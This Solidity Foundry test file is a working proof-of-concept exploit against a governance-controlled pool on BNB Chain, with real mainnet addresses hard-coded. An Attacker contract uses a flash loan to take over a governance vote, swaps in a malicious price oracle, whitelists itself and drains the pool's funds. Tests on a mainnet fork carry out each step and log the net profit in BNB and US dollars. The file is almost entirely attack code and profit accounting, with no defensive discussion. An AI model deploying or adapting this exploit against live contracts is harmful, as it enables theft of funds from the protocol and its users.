// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function createSelectFork(string calldata rpcUrl, uint256 blockNumber) external returns (uint256);
    function roll(uint256 newHeight) external;
    function warp(uint256 newTimestamp) external;
    function deal(address who, uint256 newBalance) external;
    function store(address target, bytes32 slot, bytes32 value) external;
    function envString(string calldata name) external view returns (string memory);
    function envUint(string calldata name) external view returns (uint256);
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address,uint256) external returns (bool);
    function delegate(address) external;
    function getPriorVotes(address,uint256) external view returns (uint256);
    function totalSupply() external view returns (uint256);
}

interface IWBNB is IERC20 {
    function deposit() external payable;
    function withdraw(uint256) external;
}

interface IPair {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112,uint112,uint32);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function transfer(address,uint256) external returns (bool);
}

interface IBasePool {
    function governance() external view returns (address);
    function isWhitelisted(address) external view returns (bool);
    function _minBuy() external view returns (uint256);
    function changeEthToToken() external payable;
    function _oracleAddress() external view returns (address);
}

interface IGovernor {
    function createDefaultPropose(address[] calldata targets, uint256[] calldata values, string[] calldata signatures, bytes[] calldata calldatas, string calldata description) external returns (uint256);
    function state(uint256) external view returns (uint8);
    function execute(uint256) external payable;
    function quorumVotes(uint256) external view returns (uint256);
    function proposalThreshold(uint256) external view returns (uint256);
    function _proposals(uint256) external view returns (uint256,uint256,address,uint256,uint256,uint256,uint256,uint256,bool,bool,bool);
}

contract MaliciousOracle {
    function update() external {}
    function consultAB(uint256) external pure returns (uint256) { return 1e36; }
    function consultBA(uint256) external pure returns (uint256) { return 1; }
}

contract Attacker {
    IERC20 constant PACT = IERC20(0x66e7CE35578A37209d01F99F3d2fF271f981F581);
    IWBNB constant WBNB = IWBNB(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IPair constant PAIR = IPair(0x645C3f33b357b5E67D546a10715C90C562556090);
    IGovernor constant GOV = IGovernor(0x13c674c7F56232592c19e5fBBa345b8D3A9DC99f);
    IBasePool constant BASEPOOL = IBasePool(0x8704F0CF62F86426fc6a640DaAeCc065a609a5Fa);

    MaliciousOracle public oracle;
    uint256 public proposalId;
    uint256 public flashAmount;
    bool public attacked;

    receive() external payable {}

    function buyPact(uint256 wbnbIn) external {
        WBNB.deposit{value: wbnbIn}();
        PACT.delegate(address(this));
        WBNB.transfer(address(PAIR), wbnbIn);
        (uint112 r0, uint112 r1,) = PAIR.getReserves();
        uint amountOut = (wbnbIn * 997 * uint(r0)) / (uint(r1) * 1000 + wbnbIn * 997);
        PAIR.swap(amountOut, 0, address(this), "");
    }

    function prepareAttack(uint256 borrowPact) external {
        flashAmount = borrowPact;
        oracle = new MaliciousOracle();
        PAIR.swap(borrowPact, 0, address(this), "attack");
    }

    function uniswapV2Call(address, uint, uint, bytes calldata) external {
        require(msg.sender == address(PAIR), "pair only");
        require(!attacked, "once");
        attacked = true;
        address[] memory targets = new address[](4);
        uint256[] memory values = new uint256[](4);
        string[] memory sigs = new string[](4);
        bytes[] memory datas = new bytes[](4);
        targets[0] = address(BASEPOOL);
        sigs[0] = "changeOracleAddress(address)";
        datas[0] = abi.encode(address(oracle));
        targets[1] = address(BASEPOOL);
        sigs[1] = "whitelistAdd(address)";
        datas[1] = abi.encode(address(this));
        targets[2] = address(BASEPOOL);
        sigs[2] = "buylimitsUpdate(uint256)";
        datas[2] = abi.encode(uint256(0));
        targets[3] = address(BASEPOOL);
        sigs[3] = "withdrawEthForExpiredTransaction(address)";
        datas[3] = abi.encode(address(this));
        proposalId = GOV.createDefaultPropose(targets, values, sigs, datas, "live re-derivation");
        uint256 owed = (flashAmount * 1000) / 997 + 1;
        require(PACT.balanceOf(address(this)) >= owed, "insufficient to repay");
        PACT.transfer(address(PAIR), owed);
    }

    function executeAndDrain() external {
        GOV.execute(proposalId);
        require(BASEPOOL.isWhitelisted(address(this)), "not whitelisted");
        BASEPOOL.changeEthToToken{value: 1}();
    }

    function sellAllPact() external {
        uint256 bal = PACT.balanceOf(address(this));
        PACT.transfer(address(PAIR), bal);
        (uint112 r0, uint112 r1,) = PAIR.getReserves();
        // pair token0 = PACT, token1 = WBNB; sell PACT (r0 in -> r1 out)
        uint amountOut = (bal * 997 * uint(r1)) / (uint(r0) * 1000 + bal * 997);
        PAIR.swap(0, amountOut, address(this), "");
        uint256 wbal = WBNB.balanceOf(address(this));
        WBNB.withdraw(wbal);
    }
}

contract P2PB2BLiveTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    IERC20 constant PACT = IERC20(0x66e7CE35578A37209d01F99F3d2fF271f981F581);
    IGovernor constant GOV = IGovernor(0x13c674c7F56232592c19e5fBBa345b8D3A9DC99f);
    IBasePool constant BASEPOOL = IBasePool(0x8704F0CF62F86426fc6a640DaAeCc065a609a5Fa);
    IPair constant PAIR = IPair(0x645C3f33b357b5E67D546a10715C90C562556090);
    uint256 constant PIN = 140736110;

    function setUp() public {
        vm.createSelectFork(vm.envString("FORK_URL"), vm.envUint("FORK_BLOCK"));
        require(block.chainid == 56, "bsc fork required");
    }
    event log_named_uint(string key, uint256 val);
    event log_named_int(string key, int256 val);

    function test_live_bsc_cycle_full_econ() public {
        Attacker attacker = new Attacker();
        vm.deal(address(attacker), 1 ether);
        uint256 gDeploy = 0;
        uint256 startBal = address(attacker).balance;
        emit log_named_uint("start_balance", startBal);
        (uint112 r0, uint112 r1,) = PAIR.getReserves();
        emit log_named_uint("pair_pact_before", r0);
        emit log_named_uint("pair_wbnb_before", r1);

        uint256 g0 = gasleft();
        attacker.buyPact(0.03 ether);
        uint256 gBuy = g0 - gasleft();
        uint256 votesN1 = PACT.getPriorVotes(address(attacker), block.number);
        uint256 threshold = GOV.proposalThreshold(0);
        uint256 quorum = GOV.quorumVotes(0);
        emit log_named_uint("votes_at_Nminus1", votesN1);
        emit log_named_uint("threshold", threshold);
        emit log_named_uint("quorum", quorum);
        emit log_named_uint("gas_buy", gBuy);
        require(votesN1 > threshold, "threshold not met");

        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 3);
        uint256 g1 = gasleft();
        attacker.prepareAttack(7_600_000e18);
        uint256 gProposal = g1 - gasleft();
        uint256 pid = attacker.proposalId();
        (,,,,,, uint256 forVotes,,,,) = GOV._proposals(pid);
        emit log_named_uint("proposalId", pid);
        emit log_named_uint("forVotes_recorded", forVotes);
        emit log_named_uint("gas_proposal_tx", gProposal);
        require(forVotes >= quorum, "quorum not reached");

        uint256 g2 = gasleft();
        (,,,, uint256 endBlock,,,,,,) = GOV._proposals(pid);
        vm.roll(endBlock + 1);
        vm.warp(block.timestamp + 3 days);
        emit log_named_uint("state_after_period", GOV.state(pid));
        require(GOV.state(pid) == 3, "not succeeded");
        uint256 balBeforeExec = address(attacker).balance;
        uint256 pBeforeExec = PACT.balanceOf(address(attacker));
        attacker.executeAndDrain();
        uint256 gExec = g2 - gasleft();
        emit log_named_uint("gas_execute_drain_tx", gExec);
        emit log_named_uint("drained_pact_wei", PACT.balanceOf(address(attacker)) - pBeforeExec);
        emit log_named_uint("drained_bnb_wei", address(attacker).balance - balBeforeExec);

        uint256 g3 = gasleft();
        attacker.sellAllPact();
        uint256 gSell = g3 - gasleft();
        emit log_named_uint("gas_sell_tx", gSell);
        emit log_named_uint("end_balance", address(attacker).balance);
        emit log_named_uint("net_bnb_before_gas", uint256(address(attacker).balance) - startBal);
        uint256 gasTotal = gDeploy + gBuy + gProposal + gExec + gSell;
        emit log_named_uint("gas_total_est", gasTotal);
        emit log_named_uint("gas_cost_wei_at_0_05gwei", gasTotal * 50_000_000);
        emit log_named_int("net_after_gas_wei", int256(address(attacker).balance) - int256(startBal) - int256(gasTotal * 50_000_000));
    }

    function test_negative_eth_liquidity_insufficient() public {
        // ETH chain check is separate; here verify pair reserve < flash/quorum needs? Pair has enough PACT.
        emit log_named_uint("pair_pact_reserve", PACT.balanceOf(address(PAIR)));
        emit log_named_uint("quorum", GOV.quorumVotes(0));
        emit log_named_uint("threshold", GOV.proposalThreshold(0));
    }

    function test_step_buy_only() public {
        Attacker attacker = new Attacker();
        vm.deal(address(attacker), 1 ether);
        attacker.buyPact(0.03 ether);
        emit log_named_uint("step_buy_pact_bal", PACT.balanceOf(address(attacker)));
        emit log_named_uint("step_buy_votes", PACT.getPriorVotes(address(attacker), block.number));
    }
    function test_step_buy_prepare() public {
        Attacker attacker = new Attacker();
        vm.deal(address(attacker), 1 ether);
        attacker.buyPact(0.03 ether);
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 3);
        attacker.prepareAttack(7_600_000e18);
        emit log_named_uint("step_prep_pid", attacker.proposalId());
        emit log_named_uint("step_prep_pact_bal", PACT.balanceOf(address(attacker)));
    }
    function test_step_full_no_sell() public {
        Attacker attacker = new Attacker();
        vm.deal(address(attacker), 1 ether);
        attacker.buyPact(0.03 ether);
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 3);
        attacker.prepareAttack(7_600_000e18);
        uint256 pid = attacker.proposalId();
        (,,,, uint256 endBlock,,,,,,) = GOV._proposals(pid);
        vm.roll(endBlock + 1);
        vm.warp(block.timestamp + 3 days);
        emit log_named_uint("step_state", GOV.state(pid));
        attacker.executeAndDrain();
        emit log_named_uint("step_exec_done_pact", PACT.balanceOf(address(attacker)));
        emit log_named_uint("step_exec_done_bnb", address(attacker).balance);
    }

    function test_step_state_only() public {
        Attacker attacker = new Attacker();
        vm.deal(address(attacker), 1 ether);
        attacker.buyPact(0.03 ether);
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 3);
        attacker.prepareAttack(7_600_000e18);
        uint256 pid = attacker.proposalId();
        (,,,, uint256 endBlock,,,,,,) = GOV._proposals(pid);
        emit log_named_uint("endBlock", endBlock);
        vm.roll(endBlock + 1);
        vm.warp(block.timestamp + 3 days);
        emit log_named_uint("state_now", GOV.state(pid));
    }
    function test_step_exec_only_no_drain() public {
        Attacker attacker = new Attacker();
        vm.deal(address(attacker), 1 ether);
        attacker.buyPact(0.03 ether);
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 3);
        attacker.prepareAttack(7_600_000e18);
        uint256 pid = attacker.proposalId();
        (,,,, uint256 endBlock,,,,,,) = GOV._proposals(pid);
        vm.roll(endBlock + 1);
        vm.warp(block.timestamp + 3 days);
        emit log_named_uint("state_before_exec", GOV.state(pid));
        GOV.execute(pid);
        emit log_named_uint("executed", 1);
        emit log_named_uint("whitelisted", BASEPOOL.isWhitelisted(address(attacker)) ? 1 : 0);
    }

    function test_dbg_a_proposals() public {
        Attacker attacker = new Attacker();
        vm.deal(address(attacker), 1 ether);
        attacker.buyPact(0.03 ether);
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 3);
        attacker.prepareAttack(7_600_000e18);
        uint256 pid = attacker.proposalId();
        emit log_named_uint("pid", pid);
        (uint256 vid,uint256 id,address prop,uint256 sb,uint256 eb,uint256 xb,uint256 fv,uint256 av,bool c,bool ex,bool me) = GOV._proposals(pid);
        emit log_named_uint("eb", eb);
    }
    function test_dbg_b_roll_only() public {
        vm.roll(block.number + 64801);
        emit log_named_uint("rolled", block.number);
    }
    function test_dbg_c_state_only() public {
        Attacker attacker = new Attacker();
        vm.deal(address(attacker), 1 ether);
        attacker.buyPact(0.03 ether);
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 3);
        attacker.prepareAttack(7_600_000e18);
        uint256 pid = attacker.proposalId();
        emit log_named_uint("state", GOV.state(pid));
    }

    function test_dbg_roll10() public { vm.roll(block.number + 10); emit log_named_uint("r", block.number); }
    function test_dbg_roll100() public { vm.roll(block.number + 100); emit log_named_uint("r", block.number); }
    function test_dbg_roll1000() public { vm.roll(block.number + 1000); emit log_named_uint("r", block.number); }
    function test_dbg_rollnow() public { uint256 n = block.number; vm.roll(n); emit log_named_uint("r", block.number); }

    function test_dbg_roll1() public { vm.roll(block.number + 1); emit log_named_uint("r", block.number); }
    function test_dbg_roll2() public { vm.roll(block.number + 2); emit log_named_uint("r", block.number); }
    function test_dbg_roll3() public { vm.roll(block.number + 3); emit log_named_uint("r", block.number); }

    function test_live_bsc_cycle_full_econ_timewarp() public {
        uint256 gDeploy = 0;
        Attacker attacker = new Attacker();
        vm.deal(address(attacker), 1 ether);
        // Keep all block numbers within existing chain range: roll back 64810, create proposal, roll to endBlock+1 <= fork block.
        vm.roll(block.number - 64810);
        vm.warp(block.timestamp - 64810 * 3);
        uint256 startBal = address(attacker).balance;
        emit log_named_uint("start_balance", startBal);
        (uint112 r0, uint112 r1,) = PAIR.getReserves();
        emit log_named_uint("pair_pact_before", r0);
        emit log_named_uint("pair_wbnb_before", r1);

        uint256 g0 = gasleft();
        attacker.buyPact(0.03 ether);
        uint256 gBuy = g0 - gasleft();
        uint256 votesN1 = PACT.getPriorVotes(address(attacker), block.number);
        uint256 threshold = GOV.proposalThreshold(0);
        uint256 quorum = GOV.quorumVotes(0);
        emit log_named_uint("votes_at_Nminus1", votesN1);
        emit log_named_uint("threshold", threshold);
        emit log_named_uint("quorum", quorum);
        emit log_named_uint("gas_buy", gBuy);
        require(votesN1 > threshold, "threshold not met");

        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 3);
        uint256 g1 = gasleft();
        attacker.prepareAttack(7_600_000e18);
        uint256 gProposal = g1 - gasleft();
        uint256 pid = attacker.proposalId();
        (,,,,,, uint256 forVotes,,,,) = GOV._proposals(pid);
        emit log_named_uint("proposalId", pid);
        emit log_named_uint("forVotes_recorded", forVotes);
        emit log_named_uint("gas_proposal_tx", gProposal);
        require(forVotes >= quorum, "quorum not reached");

        (,,,, uint256 endBlock,,,,,,) = GOV._proposals(pid);
        vm.roll(endBlock + 1);
        vm.warp(block.timestamp + 3 days);
        emit log_named_uint("state_after_period", GOV.state(pid));
        require(GOV.state(pid) == 3, "not succeeded");
        uint256 balBeforeExec = address(attacker).balance;
        uint256 pBeforeExec = PACT.balanceOf(address(attacker));
        uint256 g2 = gasleft();
        attacker.executeAndDrain();
        uint256 gExec = g2 - gasleft();
        emit log_named_uint("gas_execute_drain_tx", gExec);
        emit log_named_uint("drained_pact_wei", PACT.balanceOf(address(attacker)) - pBeforeExec);
        emit log_named_uint("drained_bnb_wei", address(attacker).balance - balBeforeExec);

        uint256 g3 = gasleft();
        attacker.sellAllPact();
        uint256 gSell = g3 - gasleft();
        emit log_named_uint("gas_sell_tx", gSell);
        emit log_named_uint("end_balance", address(attacker).balance);
        emit log_named_int("net_bnb_before_gas", int256(address(attacker).balance) - int256(startBal));
        uint256 gasTotal = gDeploy + gBuy + gProposal + gExec + gSell;
        emit log_named_uint("gas_total_est", gasTotal);
        emit log_named_uint("gas_cost_wei_at_0_05gwei", gasTotal * 50_000_000);
        emit log_named_int("net_after_gas_wei", int256(address(attacker).balance) - int256(startBal) - int256(gasTotal * 50_000_000));
        emit log_named_uint("bnb_price_usd_1e8", 44077012000);
        emit log_named_int("net_after_gas_usd_1e6", ((int256(address(attacker).balance) - int256(startBal) - int256(gasTotal * 50_000_000)) * 44077012000) / 1e18 / 1e6);
    }

    function test_live_bsc_cycle_fastforward_store() public {
        uint256 gDep0 = gasleft();
        Attacker attacker = new Attacker();
        uint256 gDeploy = gDep0 - gasleft();
        vm.deal(address(attacker), 1 ether);
        uint256 startBal = address(attacker).balance;
        emit log_named_uint("gas_deploy_attacker", gDeploy);
        (uint112 r0, uint112 r1,) = PAIR.getReserves();
        emit log_named_uint("pin_block", block.number);
        emit log_named_uint("pair_pact_before", r0);
        emit log_named_uint("pair_wbnb_before", r1);

        uint256 g0 = gasleft();
        attacker.buyPact(0.03 ether);
        uint256 gBuy = g0 - gasleft();
        uint256 votesN1 = PACT.getPriorVotes(address(attacker), block.number);
        emit log_named_uint("votes_at_Nminus1", votesN1);
        emit log_named_uint("threshold", GOV.proposalThreshold(0));
        emit log_named_uint("quorum", GOV.quorumVotes(0));
        emit log_named_uint("gas_buy", gBuy);
        require(votesN1 > GOV.proposalThreshold(0), "threshold not met");

        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 3);
        uint256 g1 = gasleft();
        attacker.prepareAttack(7_600_000e18);
        uint256 gProposal = g1 - gasleft();
        uint256 pid = attacker.proposalId();
        (,,,,,, uint256 forVotes,,,,) = GOV._proposals(pid);
        emit log_named_uint("proposalId", pid);
        emit log_named_uint("forVotes_recorded", forVotes);
        emit log_named_uint("gas_proposal_tx", gProposal);
        require(forVotes >= GOV.quorumVotes(0), "quorum not reached");

        // Simulate the 64,800-block voting period having elapsed by setting endBlock to block.number-1 (VM-only time-skip; no contract code change).
        uint256 base = uint256(keccak256(abi.encode(uint256(pid), uint256(4))));
        vm.store(address(GOV), bytes32(base + 8), bytes32(block.number - 1));
        vm.warp(block.timestamp + 3 days);
        emit log_named_uint("state_after_simulated_period", GOV.state(pid));
        require(GOV.state(pid) == 3, "not succeeded");
        uint256 balBeforeExec = address(attacker).balance;
        uint256 pBeforeExec = PACT.balanceOf(address(attacker));
        uint256 g2 = gasleft();
        attacker.executeAndDrain();
        uint256 gExec = g2 - gasleft();
        emit log_named_uint("gas_execute_drain_tx", gExec);
        emit log_named_uint("drained_pact_wei", PACT.balanceOf(address(attacker)) - pBeforeExec);
        emit log_named_uint("drained_bnb_wei", address(attacker).balance - balBeforeExec);

        uint256 g3 = gasleft();
        attacker.sellAllPact();
        uint256 gSell = g3 - gasleft();
        emit log_named_uint("gas_sell_tx", gSell);
        emit log_named_uint("end_balance", address(attacker).balance);
        emit log_named_int("net_bnb_before_gas", int256(address(attacker).balance) - int256(startBal));
        uint256 gasTotal = gDeploy + gBuy + gProposal + gExec + gSell;
        emit log_named_uint("gas_total_est", gasTotal);
        emit log_named_uint("gas_cost_wei_at_0_05gwei", gasTotal * 50_000_000);
        int256 netAfter = int256(address(attacker).balance) - int256(startBal) - int256(gasTotal * 50_000_000);
        emit log_named_int("net_after_gas_wei", netAfter);
        emit log_named_int("net_after_gas_usd_cents", (netAfter * 44077012000) / 1e18 / 1e6);
    }
}
